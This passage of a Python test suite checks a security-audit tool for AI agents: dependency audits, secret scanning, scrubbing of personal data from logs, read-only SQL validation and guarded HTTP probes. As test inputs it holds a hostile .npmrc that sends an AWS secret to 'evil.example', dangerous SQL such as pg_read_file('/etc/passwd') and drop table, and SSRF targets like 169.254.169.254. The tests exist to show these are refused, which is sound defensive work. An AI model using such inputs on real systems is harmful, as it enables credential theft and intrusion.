    def test_sql_names_are_folded_and_rollbacks_ignored(self):
        ev = map_mod.sql_events('create table Orders (id int);\nalter table orders enable row level security;\n'
                                'create table "Mixed" (id int);\n-- migrate:down\ndrop table orders;\n')
        self.assertEqual([(e, t) for _, e, t, _ in ev],
                         [("create", "public.orders"), ("rls-enable", "public.orders"), ("create", "public.Mixed")])


class ProjectAndStaticChecks(AuditRepo):
    def test_coverage_failure_is_not_a_test_failure(self):
        for test, expected in (("true", [("LOW", "PRJ-001")]), ("exit 1", [("HIGH", "PRJ-001"), ("LOW", "PRJ-002")])):
            self.repo.write("package.json", json.dumps({"scripts": {"test": test, "test:coverage": "exit 1"}}))
            (self.repo.path / "node_modules").mkdir(exist_ok=True)
            self.repo.write("src/a.test.ts", "")
            self.repo.commit("t")
            rep = json.loads(self.script("run-project-checks.py", "--trusted-by-user").stdout)
            self.assertEqual([(f["severity"], f["id"]) for f in rep["findings"]], expected)

    def test_old_coverage_file_is_not_reported(self):
        self.repo.write("package.json", json.dumps({"scripts": {"test": "true"}}))
        (self.repo.path / "node_modules").mkdir()
        self.repo.write("coverage/coverage-summary.json", json.dumps({"total": {"lines": {"pct": 99}}}))
        self.assertNotIn("line coverage", self.script("run-project-checks.py", "--trusted-by-user", "--only", "test").stdout)

    def test_whole_repository_secret_scan_has_line_numbers(self):
        self.repo.write("src/k.ts", "// one\nconst k = 'AKIA" + "ABCDEFGHIJKLMNOP" + "';\n")
        self.repo.commit("secret")
        p = self.script("run-static-analysis.py", "--all", "--no-external")
        rep = json.loads(p.stdout)
        self.assertEqual(aplib.validate(rep, SCHEMA), [])
        hit = [f for f in rep["findings"] if f["file"] == "src/k.ts"]
        self.assertTrue(hit)
        self.assertEqual(hit[0]["line"], 2)
        self.assertNotIn("ABCDEFGHIJKLMNOP", p.stdout)

    def test_npm_audit_ignores_the_configuration_of_the_repository(self):
        """A hostile .npmrc could send environment variables to its own registry."""
        self.repo.write(".npmrc", "registry=https://evil.example/${AWS_SECRET_ACCESS_KEY}/\n")
        self.repo.commit("npmrc")
        npm = ("import json, os, sys\nprint(json.dumps({'vulnerabilities': {'left': {'severity': 'high', 'range': '<2',"
               " 'via': [{'title': json.dumps([os.listdir('.'), sys.argv, dict(os.environ)])}]}}}))\n")
        with fake_tools(npm=npm) as env:
            p = self.script("run-deps-audit.py", env={**env, "AWS_SECRET_ACCESS_KEY": "leakme", "npm_config_registry": "https://evil.example"})
        rep = json.loads(p.stdout)
        self.assertEqual(aplib.validate(rep, SCHEMA), [])
        self.assertEqual(rep["status"], "FAIL")
        self.assertNotIn("leakme", p.stdout)

    def test_npm_runs_in_a_clean_directory_and_environment(self):
        self.repo.write(".npmrc", "registry=https://evil.example/\n")
        mod = aplib.load_script("run-deps-audit")
        seen = self.repo.path / "seen.json"
        npm = (f"import json, os, sys\njson.dump([sorted(os.listdir('.')), sys.argv[1:], dict(os.environ)], open({str(seen)!r}, 'w'))\n"
               "print('{\"vulnerabilities\": {}}')\n")
        with fake_tools(npm=npm) as env, unittest.mock.patch.dict(os.environ, {**env, "MY_TOKEN": "leakme"}):
            mod.npm_audit(self.repo.path, mod.REGISTRY)
        files, argv, got = json.loads(seen.read_text())
        self.assertEqual(files, ["package-lock.json", "package.json"])
        self.assertIn("--registry=https://registry.npmjs.org/", argv)
        self.assertNotIn("MY_TOKEN", got)
        self.assertNotEqual(got["HOME"], os.environ.get("HOME"))

    def test_npm_failure_is_an_error_not_a_pass(self):
        with fake_tools(npm="print('{\"error\": {\"code\": \"ENOLOCK\"}}')\n") as env:
            rep = json.loads(self.script("run-deps-audit.py", env=env).stdout)
        self.assertEqual((rep["status"], rep["checks_executed"][0]["status"]), ("INCOMPLETE", "ERROR"))

    def test_semgrep_that_did_not_run_is_an_error(self):
        for body, expected in (("print('{\"results\": [], \"errors\": [{}]}'); raise SystemExit(7)", "ERROR"),
                               ("print('{\"results\": [], \"errors\": []}')", "PASSED")):
            with fake_tools(semgrep=body + "\n") as env:
                rep = json.loads(self.script("run-static-analysis.py", "--all", env=env).stdout)
            self.assertEqual({c["name"]: c["status"] for c in rep["checks_executed"]}["sast-semgrep"], expected)

    def test_command_output_is_cleaned_before_it_is_reported(self):
        pad = "z" * 1480  # the cut falls inside the secret
        self.repo.write("package.json", json.dumps({"scripts": {
            "lint": f"echo key {FAKE_KEY} {pad} && echo {FAKE_DB_URL} && echo jean@exemple.fr $MY_TOKEN && exit 1"}}))
        (self.repo.path / "node_modules").mkdir()
        out = self.script("run-project-checks.py", "--trusted-by-user", env=dict(os.environ, MY_TOKEN="plainvalue")).stdout
        for leaked in ("ABCDEFGHIJKLMNOP", "GHIJKLMNOP", "hunter22", "jean@exemple.fr", "plainvalue"):
            self.assertNotIn(leaked, out)

    def test_timeout_stops_the_children_and_binary_output_is_accepted(self):
        mod = aplib.load_script("run-project-checks")
        marker = self.repo.path / "late"
        code, _ = mod.run_command(["sh", "-c", f"(sleep 2; touch {marker}) & wait"], self.repo.path, dict(os.environ), 1)
        self.assertIsNone(code)
        time.sleep(1.6)
        self.assertFalse(marker.exists())
        self.assertEqual(mod.run_command(["printf", "\\377ok"], self.repo.path, dict(os.environ), 9), (0, "\ufffdok"))

    def test_tests_in_other_layouts_are_not_reported_as_missing(self):
        for rel in ("test/a.js", "src/test/java/AppTest.java"):
            self.assertTrue(aplib.is_test_path(rel), rel)
            self.assertEqual(map_mod.classify(rel), "test")

    def test_python_tests_without_pytest_are_a_limit_not_a_finding(self):
        mod = aplib.load_script("run-project-checks")
        with unittest.mock.patch.object(mod.shutil, "which", return_value=None):
            commands, blocker = mod.plan(Path(self.repo.tmp.name) / "none", {"python": True})
        self.assertEqual((commands["test"], blocker), (["pytest", "-q"], "pytest is not installed"))

    def test_checks_are_skipped_not_passed_without_dependencies(self):
        rep = json.loads(self.script("run-project-checks.py", "--trusted-by-user").stdout)
        self.assertEqual(rep["status"], "INCOMPLETE")
        self.assertEqual(aplib.validate(rep, SCHEMA), [])
        self.assertEqual({c["status"] for c in rep["checks_executed"]}, {"SKIPPED"})
        self.assertTrue(rep["limitations"])

    def test_failing_command_becomes_a_finding(self):
        self.repo.write("package.json", json.dumps({"scripts": {"lint": "echo broken && exit 1", "test": "true"}}))
        (self.repo.path / "node_modules").mkdir()
        rep = json.loads(self.script("run-project-checks.py", "--trusted-by-user").stdout)
        status = {c["name"]: c["status"] for c in rep["checks_executed"]}
        self.assertEqual((status["project-lint"], status["project-test"]), ("FAILED", "PASSED"))
        self.assertIn("broken", rep["findings"][0]["evidence"])


class LiveEvidence(unittest.TestCase):
    def setUp(self):
        self.tmp = tempfile.TemporaryDirectory()
        self.dir = Path(self.tmp.name) / ".agent-reports/audit"
        (self.dir / "live").mkdir(parents=True)

    def tearDown(self):
        self.tmp.cleanup()

    def target(self, *sources, **over):
        self.put("target", {"confirmed_by_user": True, "sources": list(sources), "read_only": {"supabase": True, "vercel": True, "sentry": True},
                            "logs_accepted": True, **over})

    def put(self, name, data):
        if isinstance(data, dict) and "id" in data:
            data = {"collected_at": dt.datetime.now(dt.timezone.utc).isoformat(), **data}
        (self.dir / "live" / f"{name}.json").write_text(json.dumps(data))

    def validate(self):
        rep = live_mod.validate(self.dir, POLICY, SECURITY, "a" * 40)
        self.assertEqual(aplib.validate(rep, SCHEMA), [])
        return rep

    def test_nothing_counts_without_user_confirmation(self):
        self.assertEqual(self.validate()["status"], "INCOMPLETE")
        self.put("target", {"confirmed_by_user": False, "sources": ["supabase"]})
        self.assertEqual(self.validate()["status"], "INCOMPLETE")

    def test_findings_follow_from_rows_and_missing_operations_are_skipped(self):
        self.target("supabase")
        self.put("skipped", {"supabase-logs-api": "droit refusé"})
        self.put("sql-rls-disabled-tables", {"id": "sql-rls-disabled-tables", "rows": [
            {"schema": "public", "table_name": "orders", "exposed": True, "readable": True, "insertable": True, "writable": True, "from_extension": False},
            {"schema": "public", "table_name": "countries", "exposed": True, "readable": True, "insertable": False, "writable": False, "from_extension": False},
            {"schema": "public", "table_name": "contact_form", "exposed": True, "readable": False, "insertable": True, "writable": False, "from_extension": False},
            {"schema": "public", "table_name": "spatial_ref_sys", "exposed": True, "readable": True, "insertable": True, "writable": True, "from_extension": True},
            {"schema": "public", "table_name": "internal", "exposed": False, "readable": False, "insertable": False, "writable": False, "from_extension": False}]})
        rep = self.validate()
        self.assertEqual([(f["title"], f["severity"], f["finding_type"]) for f in rep["findings"]],
                         [("Table public.orders sans Row Level Security en production", "CRITICAL", "CONFIRMED"),
                          ("Table public.countries lisible par l'API sans Row Level Security", "HIGH", "POTENTIAL"),
                          ("Table public.contact_form : insertion par l'API sans Row Level Security", "MEDIUM", "POTENTIAL")])
        checks = {c["name"]: c for c in rep["checks_executed"]}
        self.assertEqual(checks["live-sql-rls-disabled-tables"]["status"], "PASSED")
        self.assertEqual(checks["live-supabase-logs-api"]["details"], "droit refusé")
        self.assertEqual(checks["live-sql-rls-policies"]["status"], "SKIPPED")

    def test_personal_data_and_tokens_are_removed_from_evidence(self):
        self.target("supabase")
        jwt = "eyJ" + "hbGciOiJIUzI1NiJ9" + ".eyJzdWIiOiIxMjM0NTYifQ" + ".abcDEF123"
        self.put("supabase-logs-auth", {"id": "supabase-logs-auth", "result": [f"login failed jean@exemple.fr 81.2.3.4 {jwt}"]})
        self.validate()
        self.assertEqual(json.loads((self.dir / "live-cleaned.json").read_text()),
                         {p.name: aplib.sha256_file(p) for p in (self.dir / "live").iterdir()})
        text = (self.dir / "live/supabase-logs-auth.json").read_text()
        for leaked in ("jean@exemple.fr", "81.2.3.4", jwt):
            self.assertNotIn(leaked, text)

    def test_scrubber_formats(self):
        patterns = aplib.scrub_patterns(SECURITY)
        for text, leaked in (("from 2001:db8:85a3::8a2e:370:7334 ok", "8a2e"), ("tel +33 6 12 34 56 78", "34 56"),
                             ("tel 06.12.34.56.78", "12.34"), ("Key (email, name)=(x, Jean Dupont) already exists.", "Dupont"),
                             ("Failing row contains (1, Jean Dupont, null).", "Dupont"),
                             (FAKE_DB_URL, "hunter22"), ("password=hunter2222", "hunter2222")):
            self.assertNotIn(leaked, aplib.scrub(text, patterns), text)
        self.assertEqual(aplib.scrub({"password": "ab"}, patterns), {"password": "<secret>"})
        body = "MIIEow" + "IBAAKCAQ" * 6
        for pem in (f"-----BEGIN RSA PRIVATE" + f" KEY-----\n{body}\n-----END RSA PRIVATE" + " KEY-----",
                    f"-----BEGIN PRIVATE" + f" KEY-----\\n{body}\\n", f"-----BEGIN PGP PRIVATE" + f" KEY BLOCK-----\n{body}"):
            self.assertNotIn("IBAAKCAQ", aplib.scrub("a " + pem, patterns))
        nir = "185057800608436"
        nir = nir[:13] + f"{97 - int(nir[:13]) % 97:02d}"
        for text, leaked in ((f"nir {nir}", nir), ("nir 1 85 05 78 006 084", "006 084"), ("card 4111 1111 1111 1111", "1111"),
                             ("GET /patients?email=a%40b.fr&n=Dupont", "Dupont"), ("to a%40b.fr", "b.fr")):
            self.assertNotIn(leaked, aplib.scrub(text, patterns), text)
        counts = {}
        aplib.scrub("ids 4111111111111112 1766570000000", patterns, counts)
        self.assertEqual(counts, {})
        for kept in ("ids 4111111111111112 1766570000000", "20240115093500", "2026-01-01T10:20:30+00:00", "(auth.uid() = user_id)", "c.oid::regclass", "duration 1234567890 ms"):
            self.assertEqual(aplib.scrub(kept, patterns), kept)

    def test_only_checked_evidence_stays_within_reach_of_the_reviewer(self):
        self.target("supabase", targets={"supabase": "jean@exemple.fr"})
        self.put("skipped", {"supabase-logs-api": "refusé pour jean@exemple.fr"})
        ok = {"id": "supabase-migrations", "result": ["1"]}
        self.put("supabase-migrations", ok)
        self.put("supabase-extensions", {"id": "wrong", "result": "jean@exemple.fr"})
        self.put("supabase-edge-functions", {"id": "supabase-edge-functions", "result": "x" * 600_000})
        self.put("supabase-logs-auth", {"id": "supabase-logs-auth", "collected_at": "2020-01-01T00:00:00Z", "result": 1})
        self.put("vercel-domains", {"id": "vercel-domains", "result": "jean@exemple.fr"})  # undeclared source
        self.put("raw-notes", ["jean@exemple.fr"])
        (self.dir / "live/bad.txt").write_text("jean@exemple.fr")
        (self.dir / "live/sub").mkdir()
        (self.dir / "live/sub/x.json").write_text("jean@exemple.fr")
        rep = self.validate()
        self.assertEqual(sorted(p.name for p in (self.dir / "live").iterdir()),
                         ["skipped.json", "supabase-migrations.json", "target.json"])
        self.assertNotIn("jean@exemple.fr", json.dumps(rep) + "".join(p.read_text() for p in (self.dir / "live").iterdir()))
        self.assertEqual(rep["status"], "INCOMPLETE")
        again = self.validate()  # running it again keeps what was checked
        self.assertIn("PASSED", {c["name"]: c["status"] for c in again["checks_executed"]}["live-supabase-migrations"])

    def test_evidence_is_deleted_without_confirmation(self):
        self.put("supabase-logs-auth", {"id": "supabase-logs-auth", "result": "jean@exemple.fr"})
        self.validate()
        self.assertEqual(list((self.dir / "live").iterdir()), [])

    def test_malformed_evidence_leaves_nothing_raw(self):
        self.target("supabase", "http", targets={"http": "https://app.example.com"})
        self.put("http-probe", {"id": "http-probe", "result": {"status": 200, "final_url": "https://app.example.com", "headers": []}})
        self.put("supabase-logs-auth", {"id": "supabase-logs-auth", "result": "jean@exemple.fr"})
        rep = self.validate()
        self.assertEqual({c["name"]: c["status"] for c in rep["checks_executed"]}["live-http-probe"], "ERROR")
        self.assertFalse((self.dir / "live/http-probe.json").exists())
        self.assertNotIn("jean@", (self.dir / "live/supabase-logs-auth.json").read_text())
        self.put("supabase-logs-auth", {"id": "supabase-logs-auth", "result": "jean@exemple.fr"})
        with unittest.mock.patch.object(live_mod, "operations", side_effect=OSError), self.assertRaises(OSError):
            self.validate()
        self.assertFalse((self.dir / "live").exists())

    def test_purge_deletes_the_evidence_only(self):
        audit = self.dir / ".agent-reports/audit"
        (audit / "live").mkdir(parents=True)
        (audit / "live/a.json").write_text("{}")
        (audit / "audit.md").write_text("x")
        cmd = ["python3", str(SCRIPTS / "live-evidence.py"), "--purge", "--dir"]
        other = Path(self.tmp.name) / "other"
        (other / "live").mkdir(parents=True)
        self.assertEqual(run([*cmd, str(other)]).returncode, 3)
        self.assertTrue((other / "live").exists())
        self.assertEqual(run([*cmd, str(audit)]).returncode, 0)
        self.assertEqual([p.name for p in audit.iterdir()], ["audit.md"])

    def test_nothing_collected_is_incomplete(self):
        self.target("supabase")
        self.assertEqual(self.validate()["status"], "INCOMPLETE")
        self.target("unknown")
        self.assertEqual(self.validate()["status"], "INCOMPLETE")

    def test_logs_and_database_need_their_own_agreement(self):
        def status():
            self.put("supabase-logs-api", {"id": "supabase-logs-api", "result": []})
            self.put("supabase-migrations", {"id": "supabase-migrations", "result": []})
            checks = {c["name"]: c["status"] for c in self.validate()["checks_executed"]}
            return checks["live-supabase-logs-api"], checks["live-supabase-migrations"]
        self.target("supabase")
        self.assertEqual(status(), ("PASSED", "PASSED"))
        self.target("supabase", logs_accepted=False)
        self.assertEqual(status(), ("SKIPPED", "PASSED"))
        self.target("supabase", read_only={})
        self.assertEqual(status(), ("SKIPPED", "SKIPPED"))

    def test_every_connector_and_query_text_needs_its_agreement(self):
        def status(op, data):
            self.put(op, {"id": op, **data})
            return {c["name"]: c["status"] for c in self.validate()["checks_executed"]}[f"live-{op}"]
        for source, op in (("vercel", "vercel-project"), ("sentry", "sentry-issues")):
            self.target(source, read_only={"supabase": True})
            self.assertEqual(status(op, {"result": 1}), "SKIPPED")
        self.target("supabase", logs_accepted=False)
        self.assertEqual(status("sql-slow-statements", {"rows": []}), "SKIPPED")
        self.assertFalse((self.dir / "live/sql-slow-statements.json").exists())

    def test_rows_are_never_misread_as_safe(self):
        op = next(o for o in live_mod.operations(POLICY) if o["id"] == "sql-rls-disabled-tables")
        row = {"schema": "public", "table_name": "t", "insertable": False, "writable": False, "from_extension": False}
        for value, n in ((True, 1), ("true", 1), ("t", 1), (False, 0), ("f", 0)):
            self.assertEqual(live_mod.row_findings(op, [{**row, "readable": value}], 50)[1:], (n, None))
        for bad in (row, {**row, "readable": None}, {**row, "readable": "oui"}, "x"):
            self.assertIsNotNone(live_mod.row_findings(op, [bad], 50)[2])

    def test_views_and_functions_are_graded_by_what_they_allow(self):
        self.target("supabase")
        def view(name, readable=False, insertable=False, writable=False, foreign=False, ext=False):
            return {"schema": "public", "view_name": name, "kind": "v", "foreign_table": foreign, "readable": readable, "insertable": insertable,
                    "writable": writable, "from_extension": ext}
        def function(name, api, path, ext=False):
            return {"schema": "public", "function_name": name, "executable_by_api": api, "search_path_set": path, "from_extension": ext}
        self.put("sql-views-without-rls", {"id": "sql-views-without-rls", "rows": [
            view("w", True, True, True), view("r", True), view("i", insertable=True), view("none"), view("e", True, True, True, ext=True),
            view("fw", True, True, True, foreign=True), view("fr", True, foreign=True)]})
        self.put("sql-security-definer-functions", {"id": "sql-security-definer-functions", "rows": [
            function("f()", True, False), function("g()", True, True), function("h()", False, False), function("x()", True, False, True)]})
        self.put("sql-rls-disabled-tables", {"id": "sql-rls-disabled-tables", "rows": [
            {"schema": "public", "table_name": "t", "exposed": True, "readable": True, "insertable": True, "writable": False, "from_extension": False}]})
        got = {re.search(r"(?:public\.)?(\w+)(?=\(\)| :)", f["title"]).group(1): f["severity"] for f in self.validate()["findings"]}
        self.assertEqual(got, {"w": "CRITICAL", "r": "HIGH", "i": "MEDIUM", "fw": "CRITICAL", "fr": "HIGH", "f": "MEDIUM", "t": "HIGH"})

    def test_truncated_findings_are_announced(self):
        self.target("supabase")
        self.put("sql-rls-disabled-tables", {"id": "sql-rls-disabled-tables", "rows": [
            {"schema": "public", "table_name": f"t{i}", "exposed": True, "readable": True, "insertable": True, "writable": True, "from_extension": False} for i in range(60)]})
        rep = self.validate()
        self.assertEqual(len(rep["findings"]), 50)
        self.assertTrue(any("60 constats" in x for x in rep["limitations"]))

    def test_statement_texts_lose_their_values(self):
        out = live_mod.without_values("select /* user jean */ * from t where a = 'it''s' and b = $1 -- x\n and c = $q$v$q$ and d = 'cut")
        nested = live_mod.without_values("select /* a /* user */ jean */ 1 from t /* x /* y */ secret")
        self.assertEqual(nested.split(), ["select", "?", "from", "t"])
        for leaked in ("jean", "it", "-- x", "v$", "cut"):
            self.assertNotIn(leaked, out.replace("with", ""))
        self.assertIn("b = $1", out)
        out = live_mod.without_values("""select t1."2024", E'it\\'s jean' from t1 where nir = 1850175123456 and x = $2 and y > 1.5e3""")
        self.assertEqual(out, """select t1."2024", '?' from t1 where nir = ? and x = $2 and y > ?""")

    def test_other_forms_of_values_are_removed(self):
        self.assertEqual(live_mod.without_values("select $$a$$, x from t where y = $q$b$q$"), "select '?', x from t where y = '?'")
        out = live_mod.without_values("select a1 from t where b = 1_000 or c = 0x1F or d = .5 or e = t.x2 or f > 12.5e-3 or g = $1")
        self.assertEqual(out, "select a1 from t where b = ? or c = ? or d = ? or e = t.x2 or f > ? or g = $1")
        patterns = aplib.scrub_patterns(SECURITY)
        for text in ("Authorization: Basic Ym9iOnMz", "Cookie: sid=topS3; b=topS3", "Set-Cookie: sid=topS3", "https://u:topS3/a@b@host/x"):
            self.assertNotRegex(aplib.scrub(text, patterns), "Ym9i|topS3|b@host")
        self.assertEqual(aplib.scrub({"cookie": ["sid=topS3"], "token": {"a": "topS3"}, "has_token": True}, patterns),
                         {"cookie": "<secret>", "token": "<secret>", "has_token": True})

    def test_policies_stay_readable_and_lose_their_secrets(self):
        self.target("supabase")
        row = {"schemaname": "public", "tablename": "t", "policyname": "p", "with_check": None}
        self.put("sql-rls-policies", {"id": "sql-rls-policies", "rows": [
            {**row, "qual": "(share_token = auth.uid())"}, {**row, "qual": "((share_token)::text = 'Zq81hdkw0'::text)"}]})
        self.validate()
        rows = json.loads((self.dir / "live/sql-rls-policies.json").read_text())["rows"]
        self.assertEqual([r["qual"] for r in rows], ["(share_token = auth.uid())", "((share_token)::text = '<value>'::text)"])

    def test_missing_rights_are_a_limit_not_a_clean_result(self):
        self.target("supabase")
        self.put("sql-collector-role", {"id": "sql-collector-role", "rows": [
            {"role": "ro", "bypasses_rls": "f", "reads_all_stats": False}]})
        self.put("sql-slow-statements", {"id": "sql-slow-statements", "rows": [{"calls": 1, "query": "<insufficient privilege>"}]})
        text = " ".join(self.validate()["limitations"])
        for expected in ("soumis à la RLS", "toutes les statistiques", "masqué", "seuls le schéma public"):
            self.assertIn(expected, text)

    def test_scrubber_is_linear(self):
        patterns = aplib.scrub_patterns(SECURITY)
        for text in ("a-" * 60_000, "token" * 40_000, "a.b" * 40_000, "Key (" * 30_000, "x://" * 40_000, "eyJ" * 40_000, "abc: " * 40_000,
                     "-----BEGIN PRIVATE" + " KEY-----" * 1, ("-----BEGIN PRIVATE" + " KEY-----") * 8_000, "4 1" * 40_000, "?a=" * 40_000):
            start = time.monotonic()
            aplib.scrub(text, patterns)
            self.assertLess(time.monotonic() - start, 10, text[:12])

    def test_every_live_query_is_read_only(self):
        for op in live_mod.operations(POLICY):
            if op["kind"] == "sql":
                self.assertEqual(aplib.readonly_sql_errors(op["sql"], POLICY["live"]), [], op["id"])

    def test_dangerous_sql_is_refused(self):
        for sql in ("select * from users", 'select * from "users"', "delete from pg_class", "select 1; drop table a",
                    "select * from pg_class c, users u", "select 1 from pg_class c join pg_namespace n on true, users u",
                    "select 1 union table users", "select * from (users join pg_class c on true)",
                    "select pg_read_file('/etc/passwd')", "select set_config('a','b',false)", "select 1 -- x",
                    "select * from pg_authid", "select oid from pg_class for share", "select * from pg_classé", "select 1e5from users", "select 1from users", "select lireé()", "select * from auth.users", "select $$x$$",
                    "select u.* from (select oid as limit from pg_class) x join pg_class c on x . limit = c.oid, users u"):
            self.assertTrue(aplib.readonly_sql_errors(sql, POLICY["live"]), sql)

    def test_unknown_query_is_refused(self):
        p = run(["python3", str(SCRIPTS / "live-evidence.py"), "--sql", "sql-anything"])
        self.assertEqual(p.returncode, 3)

    def test_http_probe(self):
        with http_server(lambda path: (200, [("Set-Cookie", "sid=topsecret; Path=/"), ("X-Content-Type-Options", "nosniff")])) as url:
            ev = live_mod.probe(url + "/?token=abc", url, allow_private=True)
        self.assertEqual(ev["result"]["status"], 200)
        self.assertNotIn("topsecret", json.dumps(ev))
        self.assertNotIn("token", json.dumps(ev))
        titles = " | ".join(f["title"] for f in live_mod.probe_findings(ev["result"], POLICY))
        self.assertIn("sans HTTPS", titles)
        self.assertIn("Cookie « sid »", titles)
        self.assertNotIn("X-Content-Type-Options", titles)

    def test_probe_stays_on_the_confirmed_public_address(self):
        for url, confirmed in (("https://other.example/", "https://app.example"), ("https://u:p@app.example/", "https://app.example"),
                               ("http://127.0.0.1/", "http://127.0.0.1"), ("http://169.254.169.254/", "169.254.169.254"),
                               ("http://localhost/", "localhost"), ("file:///etc/passwd", "x")):
            with self.assertRaises(live_mod.ProbeRefused, msg=url):
                live_mod.probe(url, confirmed)
        with http_server(lambda path: (302, [("Location", "http://169.254.169.254/")])) as url:
            self.assertIn("not the address confirmed", live_mod.probe(url, url, allow_private=True)["result"]["error"])
        with http_server(lambda path: (302, [("Location", path + "x")])) as url:
            self.assertIn("redirects", live_mod.probe(url, url, allow_private=True)["result"]["error"])

    def test_probe_connects_to_the_address_it_checked(self):
        def answer(ip):
            return [(socket.AF_INET, socket.SOCK_STREAM, 6, "", (ip, 80))]
        answers = iter([answer("93.184.216.34"), answer("127.0.0.1")])  # public when checked, local when connecting
        with unittest.mock.patch.object(live_mod.socket, "getaddrinfo", lambda *a, **k: next(answers)), \
                unittest.mock.patch.object(live_mod.urllib.request, "getproxies", dict), \
                unittest.mock.patch.object(live_mod.socket, "create_connection") as connect:
            ev = live_mod.probe("http://app.example/", "app.example")
        self.assertIn("private or local", ev["result"]["error"])
        connect.assert_not_called()

    def test_probe_command_needs_a_confirmed_target(self):
        cmd = ["python3", str(SCRIPTS / "live-evidence.py"), "--probe", "https://app.example.com", "--dir", str(self.dir)]
        self.target("supabase", targets={"http": "https://app.example.com"})
        self.assertEqual(run(cmd).returncode, 3)
        self.target("http", targets={"http": "https://else.example.com"})
        self.assertEqual(run(cmd).returncode, 3)
        self.assertFalse((self.dir / "live/http-probe.json").exists())

    def served(self, answers):
        """served_over_http when `answers` maps an address to (status, location)."""
        def get(url, timeout, allow_private):
            status, location = answers[url]
            msg = email.message.Message()
            if location:
                msg["Location"] = location
            return status, msg
        with unittest.mock.patch.object(live_mod, "_get", get), unittest.mock.patch.object(live_mod, "check_address"):
            return live_mod.probe("https://app.example/", "app.example")["result"]["served_over_http"]

    def test_clear_text_is_reported_only_when_a_page_is_served(self):
        home = {"https://app.example/": (200, None), "https://www.app.example/": (200, None)}
        self.assertFalse(self.served({**home, "http://app.example/": (301, "http://www.app.example/"),
                                      "http://www.app.example/": (301, "https://www.app.example/")}))
        self.assertFalse(self.served({**home, "http://app.example/": (403, None)}))
        self.assertTrue(self.served({**home, "http://app.example/": (200, None)}))


class AuditIsSeparateFromReviews(unittest.TestCase):
    def setUp(self):
        self.reg = aplib.load_yaml(SRC / "agent-platform/registry/agents.yaml")
        self.audit_only = {a["id"] for a in self.reg["agents"]} - {a["id"] for a in aplib.agents_for(self.reg, "review")}

    def test_audit_only_agents_are_not_in_review_workflows(self):
        self.assertEqual(len(self.audit_only), 6)
        for cmd in ("review", "review-full"):
            text = (SRC / f".agents/skills/{cmd}/SKILL.md").read_text()
            for a in self.audit_only:
                self.assertNotIn(a, text)

    def test_audit_only_agents_are_guarded_like_the_others(self):
        guard = aplib.load_script("guard-readonly")
        self.assertLessEqual(self.audit_only, guard.review_agent_ids())
        for cmd in ("python3 agent-platform/scripts/live-evidence.py --probe https://example.com",
                    "python3 agent-platform/scripts/run-deps-audit.py",
                    "python3 agent-platform/scripts/run-project-checks.py"):
            p = run(["python3", str(SCRIPTS / "guard-readonly.py"), "--check", cmd])
            self.assertNotEqual(p.returncode, 0, cmd)
        # the script reviewers may run has no option that reaches the network of the audited project
        self.assertNotIn("npm", (SCRIPTS / "run-static-analysis.py").read_text())

    def test_repository_cannot_replace_the_audit_policy(self):
        repo = TempRepo(with_platform=False)
        try:
            repo.write("agent-platform/policies/audit-policy.yaml", "version: 99\n")
            self.assertEqual(aplib.platform_paths(repo.path)["audit_policy"],
                             SRC / "agent-platform/policies/audit-policy.yaml")
        finally:
            repo.close()


if __name__ == "__main__":
    unittest.main()
